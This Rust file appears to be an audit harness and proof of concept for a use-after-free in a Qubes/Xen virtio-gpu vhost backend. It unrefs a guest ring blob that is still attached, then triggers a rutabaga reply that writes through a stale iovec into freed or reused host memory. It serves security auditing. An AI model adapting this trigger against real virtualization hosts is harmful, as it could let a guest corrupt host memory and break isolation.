// audit harness: guest ring blob on Xen grant memory (GRANT | NO_ADVANCE_MAP,
// as qubes-vhost-frontend maps all non-queue guest RAM), driven through the
// server's real Renderer API in the order the device does for a cross-domain
// guest: create context, create guest blob, attach it, INIT, then a query
// that makes rutabaga write its reply into the ring.

use std::{fs, os::unix::net::UnixStream};

use qubes_virtgpu_host::{renderer::Renderer, GpuConfigBuilder};
use vhost::vhost_user::Backend;
use vhost_user_backend::{VringRwLock, VringT};
use vm_memory::{
    guest_memory::FileOffset, GuestAddress, GuestMemoryAtomic, GuestMemoryMmap, GuestRegionMmap,
    MmapRange, MmapRegion, MmapXenFlags,
};

const XEN_GRANT_ADDR_OFF: u64 = 1 << 63;
const GUEST_PAGES: usize = 64;
const RING_GREF: u64 = 9;
const CAPSET_CROSS_DOMAIN: u32 = 5;
const BLOB_MEM_GUEST: u32 = 1;
const BLOB_FLAG_USE_MAPPABLE: u32 = 1;
const DRM_FORMAT_ARGB8888: u32 = 0x3432_5241;

extern "C" fn on_segv(_sig: libc::c_int, info: *mut libc::siginfo_t, _ctx: *mut libc::c_void) {
    // SAFETY: the kernel passes a valid siginfo_t for SA_SIGINFO handlers.
    let addr = unsafe { (*info).si_addr() } as usize;
    let msg = format!("RESULT: SIGSEGV writing through a stale iovec, fault address {addr:#x}\n");
    // SAFETY: write(2) and _exit(2) are async-signal-safe.
    unsafe {
        libc::write(2, msg.as_ptr().cast(), msg.len());
        libc::_exit(139);
    }
}

fn install_segv_handler() {
    // SAFETY: plain sigaction setup with a handler that only calls async-signal-safe functions.
    unsafe {
        let mut sa: libc::sigaction = std::mem::zeroed();
        let handler: extern "C" fn(libc::c_int, *mut libc::siginfo_t, *mut libc::c_void) =
            on_segv;
        sa.sa_sigaction = handler as usize;
        sa.sa_flags = libc::SA_SIGINFO;
        libc::sigaction(libc::SIGSEGV, &sa, std::ptr::null_mut());
        libc::sigaction(libc::SIGBUS, &sa, std::ptr::null_mut());
    }
}

fn cmd(header: [u8; 8], body: &[u32]) -> Vec<u8> {
    let mut v = header.to_vec();
    for w in body {
        v.extend_from_slice(&w.to_le_bytes());
    }
    v
}

fn header(cmd: u8, size: u16) -> [u8; 8] {
    let s = size.to_le_bytes();
    [cmd, 0, s[0], s[1], 0, 0, 0, 0]
}

fn main() {
    install_segv_handler();
    let guestmem = std::env::var("FAKE_GUESTMEM").expect("FAKE_GUESTMEM");
    fs::write(&guestmem, vec![0u8; GUEST_PAGES * 4096]).unwrap();

    let gntdev = fs::OpenOptions::new()
        .read(true)
        .write(true)
        .open("/dev/xen/gntdev")
        .unwrap();
    let flags = MmapXenFlags::GRANT.bits() | MmapXenFlags::NO_ADVANCE_MAP.bits();
    let range = MmapRange::new(
        GUEST_PAGES * 4096,
        Some(FileOffset::new(gntdev, 0)),
        GuestAddress(XEN_GRANT_ADDR_OFF),
        flags,
        7,
    );
    let region = MmapRegion::from_range(range).unwrap();
    let region = GuestRegionMmap::new(region, GuestAddress(XEN_GRANT_ADDR_OFF)).unwrap();
    let mem = GuestMemoryMmap::from_regions(vec![region]).unwrap();

    let vring = VringRwLock::new(GuestMemoryAtomic::new(mem.clone()), 256).unwrap();
    let (backend_sock, _peer) = UnixStream::pair().unwrap();
    let config = GpuConfigBuilder::default().build().unwrap();
    let mut renderer = Renderer::new(&vring, &config, Backend::from_stream(backend_sock));

    renderer
        .create_context(1, CAPSET_CROSS_DOMAIN, Some("exp-u35"))
        .unwrap();
    let ring = GuestAddress(XEN_GRANT_ADDR_OFF + RING_GREF * 4096);
    renderer
        .resource_create_blob(
            0,
            1,
            0,
            4096,
            BLOB_MEM_GUEST,
            BLOB_FLAG_USE_MAPPABLE,
            vec![(ring, 4096)],
            &mem,
        )
        .unwrap();
    renderer.context_attach_resource(1, 1).unwrap();
    eprintln!("[harness] ring blob created and attached; INIT with query ring = resource 1");

    let reused = std::env::var_os("HARNESS_REUSE").map(|_| {
        // SAFETY: anonymous private mapping, only read back below.
        let p = unsafe {
            libc::mmap(
                std::ptr::null_mut(),
                4096,
                libc::PROT_READ | libc::PROT_WRITE,
                libc::MAP_PRIVATE | libc::MAP_ANONYMOUS,
                -1,
                0,
            )
        };
        eprintln!("[harness] unrelated host mapping placed at {p:p}");
        p.cast::<u32>()
    });

    let mut init = cmd(header(1, 36), &[1, 0, 0]);
    init.resize(36, 0);
    renderer.submit_command(1, &mut init, &[]).unwrap();

    if std::env::var_os("HARNESS_UNREF").is_some() {
        let r = renderer.unref_resource(1);
        eprintln!("[harness] RESOURCE_UNREF of the ring while still attached: ok={}", r.is_ok());
    }

    eprintln!("[harness] GET_IMAGE_REQUIREMENTS: rutabaga now writes its reply into the ring");
    let mut query = cmd(header(2, 24), &[64, 64, DRM_FORMAT_ARGB8888, 0]);
    let r = renderer.submit_command(1, &mut query, &[]);
    eprintln!("[harness] submit returned {}", r.is_ok());

    let page = fs::read(&guestmem).unwrap();
    let off = RING_GREF as usize * 4096;
    let stride0 = u32::from_le_bytes(page[off..off + 4].try_into().unwrap());
    let size = u64::from_le_bytes(page[off + 40..off + 48].try_into().unwrap());
    println!("RESULT: guest ring page after reply: strides[0]={stride0} size={size}");
    if let Some(p) = reused {
        // SAFETY: p is the live 4096-byte anonymous mapping created above.
        let host_word = unsafe { p.read_volatile() };
        println!("RESULT: unrelated host mapping first word after reply: {host_word}");
    }
}
